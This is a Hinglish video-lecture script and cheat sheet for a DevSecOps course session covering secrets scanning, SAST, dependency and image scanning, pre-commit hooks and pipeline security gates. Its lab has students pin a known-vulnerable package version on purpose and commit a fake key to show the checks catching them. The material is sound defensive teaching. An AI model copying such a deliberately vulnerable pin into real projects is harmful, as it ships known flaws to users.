**[VISUAL: A decoder card: inspection at every point → DevSecOps, "shift left"; a check for keys → secrets scanning (Gitleaks, GitHub push protection); the blueprint inspector → SAST (CodeQL, SonarQube); the supplier recall list → dependency scanning, SCA (pip-audit, Dependabot); the X-ray of the stall design → container image scanning (Trivy; images come in Session 21); the master-plan check → IaC scanning (Checkov, tfsec; Terraform comes in Session 27); the designer's own desk check → a `pre-commit` hook; "cannot be skipped" → a required status check; the triage board → severity thresholds, `.trivyignore` with reason and expiry.]**

**(Voiceover):**
Har padaav par inspection hai DevSecOps, ya shift left. Chaabi ki jaanch hai secrets scanning. Blueprint inspector hai SAST, supplier recall list hai dependency scanning yaani SCA, stall design ka X-ray hai container image scanning, aur master plan ki jaanch hai IaC scanning. Designer ki desk ki jaanch hai `pre-commit` hook, aur na chhodi ja sakne wali jaanch hai required check.

### [02:15 – 03:00] Scene 3: Security Aakhir mein Kyun Nahi
**[VISUAL: A timeline: code → build → test → deploy → live. At the far end a security reviewer holds a "stop" sign and the release slips by weeks. The next frame: small security gates placed along the whole timeline.]**

**(Voiceover):**
Purane tareeke mein security team release ke bilkul aakhir mein aati thi. Ek bada issue mila to hafton ki deri. DevSecOps ka matlab hai ki security pipeline ke har stage par chhote automatic checks ban kar rahe, shuru se. Isse "shift left" kehte hain: problem jitni jaldi pakdi, utni sasti. Aur ek aur faayda: developer ko jawab turant milta hai, usi pull request mein, jab wo kaam abhi uske dimaag mein hai.

### [03:00 – 04:00] Scene 4: Security Checks ki Parten
**[VISUAL: A pipeline with five security points. 1 Secrets scan (Gitleaks). 2 SAST for our own code (CodeQL, SonarQube). 3 Dependency check (pip-audit, Dependabot). 4 Container image scan (Trivy). 5 Infrastructure code scan (Checkov, tfsec). Each with a one-line "catches".]**

**(Voiceover):**
Paanch parten yaad rakho. Ek: secrets scan, jaise Gitleaks, jo dekhta hai ki kisi ne key ya token commit to nahi kiya. Do: SAST, jaise CodeQL ya SonarQube, jo hamare apne code mein galat pattern dhoondhta hai, jaise SQL injection. Teen: dependency scan, yaani SCA, jaise pip-audit aur Dependabot, jo bahar ke packages ki known kamzoriyan dhoondhta hai. Chaar: image scan, jaise Trivy, jo Docker image ke andar ke packages jaanchta hai. Paanch: infrastructure code ka scan, jaise Terraform ke liye Checkov, jo hum aage dekhenge. Har tool alag cheez pakadta hai, aur koi ek tool sab kuch nahi karta.

### [04:00 – 05:00] Scene 5: Pehla Gate: Commit se Pehle
**[VISUAL: A developer's laptop. `git commit` runs a `pre-commit` hook that calls `gitleaks protect --staged` and refuses the commit with a message showing the line and file. A line "the hook is the first gate; the pipeline is the second".]**

**(Voiceover):**
Sabse sasta gate commit se pehle hai. Session 16 ka pre-commit hook yaad hai? Ek hook jo staged files par secrets scan chalaye, jaise `gitleaks protect --staged`, ya naye version ka `gitleaks git --staged`, aur secret mile to commit hone hi na de. Ye pehla gate hai, kyunki key commit hone se pehle hi rok li jaati hai, aur history mein kabhi jaati hi nahi. Par hook developer ke apne laptop par hai aur use skip kiya ja sakta hai, `--no-verify` se. Isliye pipeline dusra gate hai, jise koi skip nahi kar sakta. Dono chahiye: ek jaldi ke liye, ek bharose ke liye.

### [05:00 – 06:10] Scene 6: Gate Sochkar Lagao: Shor Nahi, Signal
**[VISUAL: A scan report sorted by severity (CRITICAL, HIGH, MEDIUM, LOW). A policy card: "fail on CRITICAL and HIGH that have a fix; report the rest". A triage board: Fix now, Accept risk (with reason and expiry), False positive. A `.trivyignore` file with a comment line and an expiry date.]**

**(Voiceover):**
Har finding par build fail karoge, to pipeline roz tootegi, aur team use ignore karna seekh legi. Wahi shor wali baat jo Session 15 ke alarm mein thi. Isliye gate sochkar lagao. CRITICAL aur HIGH, jinka fix available hai, un par build fail. Baaki ko report karo aur plan karo. Kuch findings false positive hongi, aur kuch par risk accept karna padega, par uska karan aur samay-seema likhni chahiye, jaise `.trivyignore` mein comment ke saath. Aur ek aur niyam: security job ko required check banao, warna wo sirf suggestion rehta hai. Aur dependencies ke updates Dependabot khud pull request mein bhej deta hai, to naye version tak pahunchna roz ka chhota kaam rahe, saal ka bada nahi.

### [06:10 – 09:15] Scene 7: Lab: Security Job
**[VISUAL: A workflow with a `security` job: Gitleaks action, `pip install pip-audit && pip-audit -r requirements.txt`, and `trivy fs --severity HIGH,CRITICAL --ignore-unfixed --exit-code 1 .`. A deliberately old vulnerable package pin fails the job. After the upgrade, the job passes and the pull request check turns green.]**

**(Voiceover):**
Lab. Workflow mein ek `security` job jodo. Secrets scan ke liye Gitleaks ka official action. Dependencies ke liye `pip install pip-audit && pip-audit -r requirements.txt`. Aur Trivy ka filesystem scan: `trivy fs --severity HIGH,CRITICAL --ignore-unfixed --exit-code 1 .`. Ab `requirements.txt` mein jaan boojh kar ek purana, jaana-maana vulnerable package version rakho, aur dekho ki job fail hoti hai. Report padho: package, kamzori ka ID, aur kis version mein fix hai. Version upgrade karo aur job pass karao. Phir ek pre-commit hook lagao jo gitleaks se staged files dekhe, aur ek nakli key likh kar commit karne ki koshish karo: hook use rok dega. Naye tool versions ke liye unki official docs dekhna.

### [09:15 – 10:10] Scene 8: Recap aur Bridge
**[VISUAL: A card: "shift left · secrets / SAST / dependency / image / IaC · hook first, pipeline second · fail on fixable HIGH+ · triage with reasons · required check".]**

**(Voiceover):**
Recap: Git, Jenkins, GitHub Actions aur security gates. Pipeline ab security checks ke saath chalti hai. Par abhi tak pipeline jo artifact banati hai, wo ek jar ya zip file hai, jise chalane ke liye har server par sahi Java ya Python version chahiye. Ab hum use ek container image mein pack karenge, jo har server par ek jaisa chalega, aur "mere laptop par to chal raha tha" wali baat hamesha ke liye khatam. Agla session: Docker. Kahaani mein agla kadam: event ke andar stall, aur stall design.

---

# 📎 Student handout: Session 20 cheat sheet
*Not spoken. Shown on screen at the end, or given as a download.*

| Cheez | Yaad rakho |
|---|---|
| Workflow | `.github/workflows/*.yml`; `on`, `jobs`, `runs-on`, `steps` |
| Jenkins se tulna | Jenkinsfile → workflow, stage → job, agent → runner |
| Events | `push`, `pull_request`, `workflow_dispatch`, `schedule` (UTC) |
| Runner | Hosted (naya VM, minutes ka hisaab) vs self-hosted (public repo par nahi) |
| Pin | Branch nahi; tag theek; SHA sabse surakshit; Dependabot se update |
| GitLab CI | `.gitlab-ci.yml`; `stages`, `image`, `script`, `rules`, `needs`; runner + `tags`; `pages` job + `public` |
| Cache | Key = lockfile ka hash; cache sirf speed ke liye |
| Matrix | Combinations; `fail-fast`; `include` / `exclude`; minutes guna ho jaate hain |
| Concurrency | `cancel-in-progress: true` purani run ko roke |
| Artifacts | `upload` / `download`; `needs`; `if`; naam har run mein alag |
| Reusable workflow | `workflow_call`; version tag `@v1` |
| Secrets | Scope chhota; fork ko nahi milte; masking parda hai |
| Permissions | `permissions:` kam se kam; environment approval |
| Script injection | `${{ }}` ko `run` mein mat daalo; `env:` se do |
| OIDC | `id-token: write`; trust policy mein repo + branch ya environment |
| Leak | Pehle revoke, phir logs, phir history, phir pehra |
| DevSecOps parten | Secrets, SAST, dependency, image, IaC |
| Gate | Hook pehla, pipeline doosra; fixable HIGH+ par fail; triage reason + expiry |
| Safai | Test secrets, role, OIDC provider, extra runners |

**Kahaani se asli naam (notebook ke liye):**

| Kahaani | Asli naam |
|---|---|
| Vault ke andar ki conveyor, uski sheet | GitHub Actions, workflow file |
| Conveyor ko jagaane wali ghatna | Event (`on:`) |
| Saath saath stations, andar ke kadam | Jobs, steps |
| Vault ki taazi workbench, apni workbench | GitHub-hosted runner, self-hosted runner |
| Doosra vault | GitLab (`.gitlab-ci.yml`) |
| Udhaar aujaar, uska serial number | Action (`uses:`), full commit SHA |
| Kal ke saamaan ki shelf, ungli ki chhaap | Cache, cache key |
| Har combination par jaanch | Matrix |
| Purani run band karna | `concurrency` |
| Agle station ko tray | Artifacts with `needs` |
| Saanjhi conveyor sheet | Reusable workflow |
| Timetable, deewar ka button | `schedule`, `workflow_dispatch` |
| Vault ki key cabinet | GitHub secrets |
| "Haan" wala production darwaza | Environment with required reviewers |
| Title jo hukm ban gaya, label wala lifafa | Script injection, `env:` |
| Taazi signed chitthi, badge desk, desk ka niyam | OIDC token, AWS STS, trust policy (`sub`) |
| Kuch minute ka duty badge | Temporary credentials from a role |
| Chaabi ki jaanch | Secrets scanning |
| Blueprint inspector | SAST (CodeQL, SonarQube) |
| Supplier parts ki recall list | Dependency scanning (SCA) |
| Stall design ka X-ray | Container image scan (Trivy) |
| Master plan ki jaanch | IaC scan (Checkov) |
| Designer ki desk ki jaanch | `pre-commit` hook |
